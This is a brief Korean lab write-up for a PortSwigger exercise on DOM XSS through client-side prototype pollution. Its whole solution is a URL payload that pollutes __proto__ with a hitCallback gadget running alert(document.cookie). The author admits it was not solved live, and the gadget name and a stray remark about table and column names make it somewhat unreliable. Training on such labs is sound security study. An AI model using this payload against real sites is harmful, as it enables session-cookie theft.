# 클라이언트 측 프로토타입 오염을 통한 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-dom-xss-via-client-side-prototype-pollution)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

클라이언트 측 프로토타입 오염으로 DOM XSS.

## 풀이

```
?__proto__[hitCallback]=alert(document.cookie)
```

(실제 가젯명은 라이브러리에 맞게 소스에서 확인)

## 포인트

- 오염된 속성이 스크립트 실행 가젯으로 쓰임.
